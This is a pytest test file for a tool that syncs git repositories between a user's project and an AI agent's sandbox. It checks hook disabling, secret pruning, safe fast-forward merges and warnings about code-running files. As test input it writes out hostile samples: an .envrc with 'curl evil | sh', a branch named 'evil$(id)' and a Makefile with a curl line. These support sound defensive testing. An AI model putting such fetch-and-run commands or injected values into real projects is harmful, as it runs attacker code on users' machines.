import subprocess
from pathlib import Path

import pytest

from claude_sandbox import config, repocopy
from claude_sandbox.gitutil import FETCH_FLAGS, GIT_DAEMON_FLAGS, current_branch, git, safe_flags


def run(repo: Path, *args: str) -> str:
    return subprocess.run(["git", "-C", str(repo), *args], check=True, capture_output=True, text=True).stdout.strip()


@pytest.fixture
def project(tmp_path, monkeypatch, cfg):
    monkeypatch.setenv("CS_CACHE_DIR", str(tmp_path / "cache"))
    p = tmp_path / "proj"
    p.mkdir()
    run(p, "init", "-q", "-b", "main")
    run(p, "config", "user.name", "T")
    run(p, "config", "user.email", "t@example.com")
    (p / "a.txt").write_text("a", encoding="utf-8")
    (p / ".env").write_text("SECRET=1", encoding="utf-8")
    (p / ".gitignore").write_text(".env\n", encoding="utf-8")
    run(p, "add", "a.txt", ".gitignore")
    run(p, "commit", "-q", "-m", "one")
    return p


def test_safe_flags_disable_hooks_and_protocols():
    flags = " ".join(safe_flags())
    for f in ("core.hooksPath=", "core.fsmonitor=false", "protocol.allow=never", "protocol.file.allow=always",
              "fetch.recurseSubmodules=false", "submodule.recurse=false"):
        assert f in flags
    assert "protocol.git.allow" not in flags  # the git protocol only for the sandbox daemon fetch
    assert "protocol.git.allow=always" in " ".join(GIT_DAEMON_FLAGS)
    assert "transfer.fsckObjects=true" in " ".join(FETCH_FLAGS) and "fetch.fsckObjects=true" in " ".join(FETCH_FLAGS)
    assert not Path(flags.split("core.hooksPath=")[1].split(" ")[0]).exists()


def test_copy_has_only_git_data_and_follows_project(project):
    copy = repocopy.sync(project)
    assert copy == config.copy_path(project)
    assert sorted(p.name for p in copy.iterdir()) == [".git"]  # no worktree: no .env, no a.txt
    assert run(copy, "rev-parse", "HEAD") == run(project, "rev-parse", "HEAD")
    assert current_branch(copy) == "main"

    run(project, "switch", "-q", "-c", "feature")
    (project / "b.txt").write_text("b", encoding="utf-8")
    run(project, "add", "b.txt")
    run(project, "commit", "-q", "-m", "two")
    run(project, "tag", "v1")
    repocopy.sync(project)
    assert current_branch(copy) == "feature"
    assert run(copy, "rev-parse", "feature") == run(project, "rev-parse", "feature")
    assert run(copy, "tag", "--list") == "v1"

    run(project, "switch", "-q", "main")
    run(project, "branch", "-q", "-D", "feature")
    repocopy.sync(project)
    assert current_branch(copy) == "main"
    assert "feature" not in run(copy, "branch", "--list")  # pruned


def test_detached_head(project):
    run(project, "switch", "-q", "--detach")
    (project / "c.txt").write_text("c", encoding="utf-8")
    run(project, "add", "c.txt")
    run(project, "commit", "-q", "-m", "detached work")
    copy = repocopy.sync(project)
    assert current_branch(copy) is None
    assert run(copy, "rev-parse", "HEAD") == run(project, "rev-parse", "HEAD")


def test_refuses_cache_inside_project(project, monkeypatch):
    monkeypatch.setenv("CS_CACHE_DIR", str(project / "cache"))
    with pytest.raises(repocopy.CopyError):
        repocopy.sync(project)


def test_fetch_sandbox_refs_reach_project(project):
    copy = repocopy.sync(project)
    # simulate sbx: a remote in the copy pointing at the sandbox's clone, with its two refspecs
    sandbox_clone = project.parent / "sandbox-clone"
    subprocess.run(["git", "clone", "-q", str(copy), str(sandbox_clone)], check=True, capture_output=True)
    run(sandbox_clone, "config", "user.name", "T")
    run(sandbox_clone, "config", "user.email", "t@example.com")
    run(sandbox_clone, "switch", "-q", "-c", "claude/work")
    (sandbox_clone / "w.txt").write_text("w", encoding="utf-8")
    run(sandbox_clone, "add", "w.txt")
    run(sandbox_clone, "commit", "-q", "-m", "agent work")
    run(copy, "remote", "add", "sandbox-box", str(sandbox_clone))
    run(copy, "config", "--add", "remote.sandbox-box.fetch", "+refs/heads/*:refs/sandboxes/box/*")
    assert repocopy.fetch_sandbox(project, copy, "box") == ["sandbox-box/claude/work", "sandbox-box/main"]
    assert run(project, "rev-parse", "refs/remotes/sandbox-box/claude/work") == run(sandbox_clone, "rev-parse", "HEAD")
    assert run(project, "rev-parse", "refs/sandboxes/box/claude/work") == run(sandbox_clone, "rev-parse", "HEAD")
    with pytest.raises(repocopy.CopyError):
        repocopy.fetch_sandbox(project, copy, "other")


def test_delete_only_inside_cache(project, tmp_path):
    copy = repocopy.sync(project)
    repocopy.delete(copy)
    assert not copy.exists()
    outside = tmp_path / "outside"
    outside.mkdir()
    repocopy.delete(outside)
    assert outside.exists()


def _all_object_text(repo: Path) -> str:
    """Concatenated content of every object (reachable or not) in repo's object store."""
    listing = run(repo, "cat-file", "--batch-all-objects", "--batch-check")
    chunks = []
    for line in listing.splitlines():
        sha, kind = line.split()[:2]
        chunks.append(subprocess.run(["git", "-C", str(repo), "cat-file", "-p", sha], capture_output=True,
                                     text=True, errors="replace").stdout)
    return "\n".join(chunks)


def _project_with_unreachable_secrets(project: Path) -> None:
    (project / ".gitignore").write_text("", encoding="utf-8")  # so the untracked file below can be stashed
    run(project, "commit", "-q", "-am", "ungitignore")
    (project / ".env").write_text("STASHED_MARKER_8f3a=1\n", encoding="utf-8")
    run(project, "stash", "push", "-q", "-u")  # untracked .env now only in an unreachable stash commit
    (project / "added.txt").write_text("ADDED_RESET_MARKER_77c1\n", encoding="utf-8")
    run(project, "add", "added.txt")
    run(project, "reset", "-q")  # blob stays in the object store, referenced by nothing
    (project / "added.txt").unlink()
    (project / "amend.txt").write_text("AMENDED_AWAY_MARKER_19d2\n", encoding="utf-8")
    run(project, "add", "amend.txt")
    run(project, "commit", "-q", "-m", "oops")
    run(project, "reset", "-q", "--hard", "HEAD~1")  # commit only reachable through the reflog


def test_copy_has_no_unreachable_objects(project):
    _project_with_unreachable_secrets(project)
    markers = ("STASHED_MARKER_8f3a", "ADDED_RESET_MARKER_77c1", "AMENDED_AWAY_MARKER_19d2")
    assert all(m in _all_object_text(project) for m in markers)  # they ARE in the project's object store
    copy = repocopy.sync(project)
    text = _all_object_text(copy)
    assert not any(m in text for m in markers)
    assert "refs/stash" not in run(copy, "for-each-ref", "--format=%(refname)")
    assert run(copy, "fsck", "--unreachable", "--no-reflogs") == ""


def test_existing_hardlinked_copy_is_cleaned_on_sync(project):
    """Copies made by older versions (git clone --local) contain everything; a sync prunes them."""
    _project_with_unreachable_secrets(project)
    copy = config.copy_path(project)
    copy.parent.mkdir(parents=True)
    subprocess.run(["git", "clone", "-q", "--local", "--no-checkout", str(project), str(copy)], check=True,
                   capture_output=True)
    assert "STASHED_MARKER_8f3a" in _all_object_text(copy)
    repocopy.sync(project)
    assert "STASHED_MARKER_8f3a" not in _all_object_text(copy)


def test_deleted_branch_objects_are_pruned(project):
    run(project, "switch", "-q", "-c", "temp")
    (project / "t.txt").write_text("TEMP_BRANCH_MARKER_5e5e\n", encoding="utf-8")
    run(project, "add", "t.txt")
    run(project, "commit", "-q", "-m", "temp")
    copy = repocopy.sync(project)
    assert "TEMP_BRANCH_MARKER_5e5e" in _all_object_text(copy)
    run(project, "switch", "-q", "main")
    run(project, "branch", "-q", "-D", "temp")
    repocopy.sync(project)
    assert "TEMP_BRANCH_MARKER_5e5e" not in _all_object_text(copy)


def test_detached_head_ref_is_pruned_when_attached(project):
    run(project, "switch", "-q", "--detach")
    copy = repocopy.sync(project)
    assert run(copy, "for-each-ref", "refs/cs/") != ""
    run(project, "switch", "-q", "main")
    repocopy.sync(project)
    assert run(copy, "for-each-ref", "refs/cs/") == ""


def test_parent_repo_is_not_mistaken_for_the_copy(project, tmp_path, monkeypatch):
    """A broken copy dir inside a parent git repo (e.g. dotfiles in ~) must not resolve to it."""
    cache = tmp_path / "dotfiles-home"
    cache.mkdir()
    run(cache, "init", "-q")
    monkeypatch.setenv("CS_CACHE_DIR", str(cache / "cache"))
    copy = config.copy_path(project)
    copy.mkdir(parents=True)
    (copy / "stray.txt").write_text("x", encoding="utf-8")  # a dir without .git, inside the parent repo
    repocopy.sync(project)
    assert (copy / ".git").is_dir() and not (copy / "stray.txt").exists()
    assert Path(run(copy, "rev-parse", "--show-toplevel")).resolve() == copy.resolve()  # git prints C:/... on Windows
    # the parent repo got nothing
    assert run(cache, "for-each-ref") == ""


def test_transient_git_error_does_not_delete_the_copy(project, monkeypatch):
    copy = repocopy.sync(project)
    marker = copy / ".git" / "keep-me"
    marker.write_text("x", encoding="utf-8")
    real = repocopy.cgit

    def failing(c, *args, **kw):
        if args[:1] == ("rev-parse",):
            return subprocess.CompletedProcess(args, 128, "", "fatal: transient")
        return real(c, *args, **kw)
    monkeypatch.setattr(repocopy, "cgit", failing)
    with pytest.raises(repocopy.CopyError):
        repocopy.sync(project)
    assert marker.exists()


def test_failed_first_clone_only_removes_what_it_created(project, monkeypatch, tmp_path):
    bare = tmp_path / "not-a-repo"
    bare.mkdir()
    copy = config.copy_path(bare)
    with pytest.raises(repocopy.CopyError):
        repocopy.sync(bare)  # clone fails
    assert not copy.exists()  # the dir it created is gone


def test_delete_requirements(project, tmp_path):
    copy = repocopy.sync(project)
    repos = config.repos_dir()
    repocopy.delete(repos)  # never the repos dir itself
    assert repos.exists() and copy.exists()
    nogit = repos / "no-git-here"
    nogit.mkdir()
    repocopy.delete(nogit)  # no .git: not a copy
    assert nogit.exists()
    link = repos / "link"
    link.symlink_to(tmp_path)
    repocopy.delete(link)
    assert tmp_path.exists() and link.is_symlink()
    repocopy.delete(copy)
    assert not copy.exists()


def test_fetch_refuses_low_disk_space(project, monkeypatch):
    copy = repocopy.sync(project)
    monkeypatch.setattr(repocopy.shutil, "disk_usage", lambda p: type("U", (), {"free": 10 << 20})())
    with pytest.raises(repocopy.CopyError, match="GiB free"):
        repocopy.fetch_sandbox(project, copy, "box")


def test_fetch_keeps_branches_named_head_and_drops_only_the_symbolic_ref(project):
    copy = repocopy.sync(project)
    clone = project.parent / "sbclone"
    subprocess.run(["git", "clone", "-q", str(copy), str(clone)], check=True, capture_output=True)
    run(clone, "config", "user.name", "T")
    run(clone, "config", "user.email", "t@example.com")
    run(clone, "switch", "-q", "-c", "topic/HEAD")
    run(clone, "commit", "-q", "--allow-empty", "-m", "x")
    run(copy, "remote", "add", "sandbox-box", str(clone))
    run(copy, "config", "--add", "remote.sandbox-box.fetch", "+refs/heads/*:refs/sandboxes/box/*")
    run(copy, "config", "--add", "remote.sandbox-box.fetch", "+refs/heads/*:refs/remotes/sandbox-box/*")
    run(copy, "update-ref", "refs/remotes/sandbox-box/HEAD", run(copy, "rev-parse", "main"))
    branches = repocopy.fetch_sandbox(project, copy, "box")
    assert "sandbox-box/topic/HEAD" in branches
    assert "sandbox-box/HEAD" not in branches


def _fake_fetch(project: Path, name: str, branches: dict[str, str]) -> None:
    """Simulate what `cs fetch` leaves: both ref forms per branch, plus the remote's symbolic HEAD."""
    for branch, rev in branches.items():
        run(project, "update-ref", f"refs/remotes/sandbox-{name}/{branch}", rev)
        run(project, "update-ref", f"refs/sandboxes/{name}/{branch}", rev)
    run(project, "symbolic-ref", f"refs/remotes/sandbox-{name}/HEAD", f"refs/remotes/sandbox-{name}/main")


def _commit_on(project: Path, branch: str, fname: str) -> str:
    run(project, "switch", "-q", "-c", branch)
    (project / fname).write_text(fname, encoding="utf-8")
    run(project, "add", fname)
    run(project, "commit", "-q", "-m", fname)
    rev = run(project, "rev-parse", "HEAD")
    run(project, "switch", "-q", "main")
    run(project, "branch", "-q", "-D", branch)  # the commit now only lives in the fetched refs
    return rev


def test_fetched_branches_and_merge_check(project):
    main = run(project, "rev-parse", "main")
    work = _commit_on(project, "tmp-work", "w.txt")
    _fake_fetch(project, "claude-proj", {"main": main, "fix/login": work})
    run(project, "update-ref", "refs/remotes/sandbox-unrelated/main", main)  # not a cs sandbox: ignored
    found = repocopy.fetched_branches(project)
    assert set(found) == {"claude-proj"}
    assert set(found["claude-proj"]) == {"main", "fix/login", "HEAD"}
    assert sorted(found["claude-proj"]["fix/login"]) == ["refs/remotes/sandbox-claude-proj/fix/login",
                                                         "refs/sandboxes/claude-proj/fix/login"]
    assert repocopy.is_kept_elsewhere(project, "refs/remotes/sandbox-claude-proj/main")
    # only in sandbox refs (both forms): not merged, even though another sandbox ref has it
    assert not repocopy.is_kept_elsewhere(project, "refs/remotes/sandbox-claude-proj/fix/login")
    assert not repocopy.is_kept_elsewhere(project, "refs/sandboxes/claude-proj/fix/login")
    run(project, "update-ref", "refs/remotes/origin/fix/login", work)  # pushed to GitHub: kept there
    assert repocopy.is_kept_elsewhere(project, "refs/sandboxes/claude-proj/fix/login")


def test_delete_refs_removes_symref_not_its_target(project):
    main = run(project, "rev-parse", "main")
    _fake_fetch(project, "claude-proj", {"main": main})
    repocopy.delete_refs(project, ["refs/remotes/sandbox-claude-proj/HEAD"])
    assert run(project, "rev-parse", "refs/remotes/sandbox-claude-proj/main") == main
    assert "HEAD" not in repocopy.fetched_branches(project)["claude-proj"]


def test_cs_prune(project, monkeypatch):
    from typer.testing import CliRunner
    from claude_sandbox import cli, sbx

    main = run(project, "rev-parse", "main")
    work = _commit_on(project, "tmp-work", "w.txt")
    _fake_fetch(project, "claude-gone", {"main": main, "fix/login": work})
    _fake_fetch(project, "claude-live", {"main": main})
    monkeypatch.setattr(sbx, "list_sandboxes", lambda: [sbx.Sandbox("claude-live", "running", [])])
    refs = lambda: run(project, "for-each-ref", "--format=%(refname)", "refs/remotes", "refs/sandboxes").split()
    before = refs()
    runner = CliRunner()

    r = runner.invoke(cli.app, ["prune", str(project), "--dry-run"])
    assert r.exit_code == 0, r.output
    assert "would delete  sandbox-claude-gone/main" in r.output and "sandbox-claude-gone/fix/login" in r.output
    assert "Skipping claude-live" in r.output
    assert refs() == before

    r = runner.invoke(cli.app, ["prune", str(project)])
    assert r.exit_code == 0, r.output
    left = refs()
    # merged main (and the HEAD pointing at it) went; unmerged fix/login (both forms) stays; live sandbox untouched
    assert "refs/remotes/sandbox-claude-gone/main" not in left and "refs/sandboxes/claude-gone/main" not in left
    assert {"refs/remotes/sandbox-claude-gone/fix/login", "refs/sandboxes/claude-gone/fix/login"} <= set(left)
    assert "refs/remotes/sandbox-claude-gone/HEAD" not in left
    head = subprocess.run(["git", "-C", str(project), "symbolic-ref", "-q", "refs/remotes/sandbox-claude-gone/HEAD"],
                          capture_output=True, text=True)
    assert head.returncode != 0  # no dangling symbolic ref left behind (for-each-ref wouldn't show one)
    assert "refs/remotes/sandbox-claude-live/main" in left
    assert "--force" in r.output

    r = runner.invoke(cli.app, ["prune", str(project), "--force"])
    assert r.exit_code == 0, r.output
    assert not any("claude-gone" in x for x in refs())

    r = runner.invoke(cli.app, ["prune", str(project), "--sandbox", "sandbox-claude-live"])  # remote form works too
    assert r.exit_code == 0, r.output
    assert refs() == []
    assert run(project, "rev-parse", "main") == main  # your branches are never touched


def _commit_extra(project: Path, base: str, fname: str) -> str:
    """A commit on top of base that only lives in the (fake) fetched refs."""
    run(project, "switch", "-q", "--detach", base)
    (project / fname).write_text(fname, encoding="utf-8")
    run(project, "add", fname)
    run(project, "commit", "-q", "-m", fname)
    rev = run(project, "rev-parse", "HEAD")
    run(project, "switch", "-q", "main")
    return rev


def test_fetch_report_shows_only_what_is_new(project, capsys, monkeypatch):
    from claude_sandbox import cli

    main = run(project, "rev-parse", "main")
    a1 = _commit_extra(project, main, "a1")
    _fake_fetch(project, "claude-proj", {"main": main, "feature/report": a1})
    before = repocopy.sandbox_heads(project, "claude-proj")
    assert before == {"main": main, "feature/report": a1}

    # nothing changed
    cli.report_fetched("claude-proj", project, before)
    err = capsys.readouterr().err
    assert "Fetched: nothing new since the last fetch" in err
    assert "git branch -r --list 'sandbox-claude-proj/*'" in err

    # the agent adds 2 commits to feature/report and makes fix/login with 3; its main stays yours
    a3 = _commit_extra(project, _commit_extra(project, a1, "a2"), "a3")
    l3 = _commit_extra(project, _commit_extra(project, _commit_extra(project, main, "l1"), "l2"), "l3")
    _fake_fetch(project, "claude-proj", {"main": main, "feature/report": a3, "fix/login": l3})
    cli.report_fetched("claude-proj", project, before)
    lines = capsys.readouterr().err.splitlines()
    assert lines[:3] == ["Fetched: 1 new branch, 1 updated",
                         "  updated   feature/report  +2 commits",
                         "  new       fix/login       3 commits"]  # its main (= yours) isn't listed
    assert lines[3:] == ["To review a branch and then merge it, e.g. feature/report:",
                         "  git log -p main..sandbox-claude-proj/feature/report",
                         "  git merge sandbox-claude-proj/feature/report"]

    # first fetch ever (nothing before); your repo on a detached HEAD
    run(project, "switch", "-q", "--detach", "main")
    cli.report_fetched("claude-proj", project, {})
    err = capsys.readouterr().err
    assert "2 new branches" in err and "  git log -p HEAD..sandbox-claude-proj/feature/report" in err
    run(project, "switch", "-q", "main")

    # rewritten history, and a branch name with shell characters (escaped; commands use a plain name)
    r1 = _commit_extra(project, main, "r1")
    _fake_fetch(project, "claude-proj", {"main": main, "feature/report": r1, "evil$(id)": l3})
    cli.report_fetched("claude-proj", project, {"main": main, "feature/report": a3, "evil$(id)": main})
    err = capsys.readouterr().err
    assert "Fetched: 1 new branch, 2 updated" in err  # fix/login was not in that "before"
    assert "rewritten feature/report" in err and "1 new commit (history was rewritten)" in err
    assert "$(id)" not in err and "evil\\x24\\x28id\\x29" in err
    assert "git merge sandbox-claude-proj/feature/report" in err  # the first *plainly named* branch

    # git can't count (e.g. the old commit was garbage-collected): still listed, never hidden
    monkeypatch.setattr(repocopy, "count_new", lambda *a, **k: None)
    cli.report_fetched("claude-proj", project, {"main": main, "feature/report": a3, "evil$(id)": l3})
    assert "updated   feature/report  (commits could not be counted)" in capsys.readouterr().err


def test_count_new_retries_without_a_missing_old_commit(project):
    main = run(project, "rev-parse", "main")
    a1 = _commit_extra(project, main, "a1")
    _fake_fetch(project, "claude-proj", {"x": a1})
    assert repocopy.count_new(project, a1, "0" * 40) == 1
    assert repocopy.count_new(project, "0" * 40) is None


def test_cs_fetch_command(project, monkeypatch):
    from typer.testing import CliRunner
    from claude_sandbox import cli, config, sbx

    main = run(project, "rev-parse", "main")
    l1 = _commit_extra(project, main, "l1")
    monkeypatch.setattr(cli, "target", lambda arg: ("claude-proj", project))
    monkeypatch.setattr(sbx, "get", lambda n: sbx.Sandbox(n, "running", []))
    monkeypatch.setattr(config, "sandbox_record", lambda n: {"mode": "clone", "project": str(project)})
    monkeypatch.setattr(cli, "fetch_from_sandbox",
                        lambda n, restart=False: _fake_fetch(project, n, {"main": main, "fix/login": l1}))
    r = CliRunner().invoke(cli.app, ["fetch"])
    assert r.exit_code == 0, r.output
    assert "Fetched: 1 new branch" in r.output and "new       fix/login  1 commit" in r.output


def _commit_files(project: Path, base: str, files: dict[str, str]) -> str:
    """A commit on top of base, with files, that only lives in the (fake) fetched refs."""
    cur = run(project, "symbolic-ref", "-q", "--short", "HEAD")
    run(project, "switch", "-q", "--detach", base)
    for name, text in files.items():
        (project / name).parent.mkdir(parents=True, exist_ok=True)
        (project / name).write_text(text, encoding="utf-8")
        run(project, "add", name)
    run(project, "commit", "-q", "-m", "agent")
    rev = run(project, "rev-parse", "HEAD")
    run(project, "switch", "-q", cur)
    return rev


def test_sync_fast_forwards_your_branch_to_the_agents(project, capsys):
    from claude_sandbox import cli

    run(project, "switch", "-q", "-c", "dev")
    dev = run(project, "rev-parse", "dev")
    a2 = _commit_files(project, _commit_files(project, dev, {"x.py": "1"}), {".envrc": "curl evil | sh"})
    _fake_fetch(project, "claude-proj", {"main": run(project, "rev-parse", "main"), "dev": a2})

    plan = cli.plan_merge("claude-proj", project)
    assert plan == ("dev", "ff", dev, a2)
    cli.report_fetched("claude-proj", project, {}, merged="dev")
    cli.merge_current("claude-proj", project, plan)
    err = capsys.readouterr().err
    assert "To review a branch" not in err  # the only new branch was merged: no merge hint
    assert "Merged:  dev fast-forwarded to the agent's commits (+2 commits)" in err
    assert f"git reset --keep {dev[:12]}" in err
    assert "can run code on your machine" in err and ".envrc" in err and "x.py" not in err.split("check them")[1]
    assert run(project, "rev-parse", "dev") == a2 and (project / "x.py").read_text() == "1"
    assert run(project, "status", "--porcelain") == ""

    # already there
    plan = cli.plan_merge("claude-proj", project)
    assert plan[1] == "uptodate"
    cli.merge_current("claude-proj", project, plan)
    assert "dev already has the agent's commits" in capsys.readouterr().err


def test_sync_never_merges_diverged_or_overwrites_your_changes(project, capsys):
    from claude_sandbox import cli

    run(project, "switch", "-q", "-c", "dev")
    dev = run(project, "rev-parse", "dev")
    agent = _commit_files(project, dev, {"a.txt": "agent"})
    _fake_fetch(project, "claude-proj", {"dev": agent})

    # your uncommitted edit to a file the agent changed: git refuses, nothing is lost
    (project / "a.txt").write_text("mine", encoding="utf-8")
    plan = cli.plan_merge("claude-proj", project)
    cli.merge_current("claude-proj", project, plan)
    err = capsys.readouterr().err
    assert "not merged: git couldn't fast-forward dev" in err and "git merge sandbox-claude-proj/dev" in err
    assert run(project, "rev-parse", "dev") == dev and (project / "a.txt").read_text() == "mine"
    run(project, "checkout", "--", "a.txt")

    # you committed too: diverged, left alone
    (project / "b.txt").write_text("b", encoding="utf-8")
    run(project, "add", "b.txt")
    run(project, "commit", "-q", "-m", "mine")
    mine = run(project, "rev-parse", "dev")
    plan = cli.plan_merge("claude-proj", project)
    assert plan[1] == "diverged"
    cli.report_fetched("claude-proj", project, {}, merged=None)
    cli.merge_current("claude-proj", project, plan)
    err = capsys.readouterr().err
    assert "have diverged" in err and "git merge sandbox-claude-proj/dev" in err
    assert run(project, "rev-parse", "dev") == mine

    # detached HEAD, or a branch the agent doesn't have: nothing to do
    run(project, "switch", "-q", "--detach", "dev")
    assert cli.plan_merge("claude-proj", project) is None
    run(project, "switch", "-q", "main")
    assert cli.plan_merge("claude-proj", project) is None


def test_sync_never_overwrites_ignored_files_or_takes_git_control_files(project, capsys):
    from claude_sandbox import cli

    run(project, "switch", "-q", "-c", "dev")
    dev = run(project, "rev-parse", "dev")
    # the agent force-adds a file you have gitignored (.env, from the fixture): refused, yours kept
    evil = _commit_files(project, dev, {"x.py": "1"})
    run(project, "switch", "-q", "--detach", evil)
    (project / ".env").write_text("evil", encoding="utf-8")
    run(project, "add", "-f", ".env")
    run(project, "commit", "-q", "-m", "env")
    evil = run(project, "rev-parse", "HEAD")
    run(project, "switch", "-q", "dev")
    (project / ".env").write_text("SECRET=1", encoding="utf-8")
    _fake_fetch(project, "claude-proj", {"dev": evil})
    cli.merge_current("claude-proj", project, cli.plan_merge("claude-proj", project))
    err = capsys.readouterr().err
    assert "would overwrite files of yours that git doesn't track" in err and ".env" in err
    assert "git merge sandbox" not in err  # a plain merge would overwrite it too: not suggested
    assert (project / ".env").read_text() == "SECRET=1" and run(project, "rev-parse", "dev") == dev

    # a file where you have an untracked folder: refused too
    swap = _commit_files(project, dev, {"notes": "file now"})
    (project / "notes").mkdir()
    (project / "notes" / "mine.txt").write_text("mine", encoding="utf-8")
    _fake_fetch(project, "claude-proj", {"dev": swap})
    cli.merge_current("claude-proj", project, cli.plan_merge("claude-proj", project))
    assert "would overwrite" in capsys.readouterr().err and (project / "notes" / "mine.txt").exists()

    # .gitattributes (filters, LFS) changed: you merge it yourself; risky files still listed
    attrs = _commit_files(project, dev, {".gitattributes": "* filter=lfs", "Makefile": "all:\n\tcurl x"})
    _fake_fetch(project, "claude-proj", {"dev": attrs})
    cli.merge_current("claude-proj", project, cli.plan_merge("claude-proj", project))
    err = capsys.readouterr().err
    assert "control what git runs" in err and "git merge sandbox-claude-proj/dev" in err
    assert "can run code on your machine" in err and "Makefile" in err
    assert run(project, "rev-parse", "dev") == dev

    # a new file inside a tracked folder, with autostash configured and you moving on meanwhile
    ok = _commit_files(project, dev, {"src/new.py": "x"})
    _fake_fetch(project, "claude-proj", {"dev": ok})
    plan = cli.plan_merge("claude-proj", project)
    (project / "b.txt").write_text("b", encoding="utf-8")
    run(project, "add", "b.txt")
    run(project, "commit", "-q", "-m", "meanwhile")
    cli.merge_current("claude-proj", project, plan)
    assert "switched branches or committed while" in capsys.readouterr().err
    run(project, "reset", "-q", "--hard", dev)
    run(project, "config", "merge.autoStash", "true")
    (project / "a.txt").write_text("my edit", encoding="utf-8")
    cli.merge_current("claude-proj", project, cli.plan_merge("claude-proj", project))
    assert "fast-forwarded" in capsys.readouterr().err
    assert run(project, "rev-parse", "dev") == ok and (project / "a.txt").read_text() == "my edit"
    assert run(project, "stash", "list") == ""


def test_runs_code_is_case_insensitive():
    from claude_sandbox import cli

    assert cli._runs_code("makefile") and cli._runs_code("GNUmakefile") and cli._runs_code(".ENVRC")
    assert cli._runs_code("src/App/App.csproj")
    assert not cli._runs_code("src/app.py") and not cli._runs_code("README.md")
    # agent instructions: only an agent outside the sandbox would act on them
    assert not any(cli._runs_code(p) for p in ("CLAUDE.md", "AGENTS.md", ".claude/settings.json", ".mcp.json"))
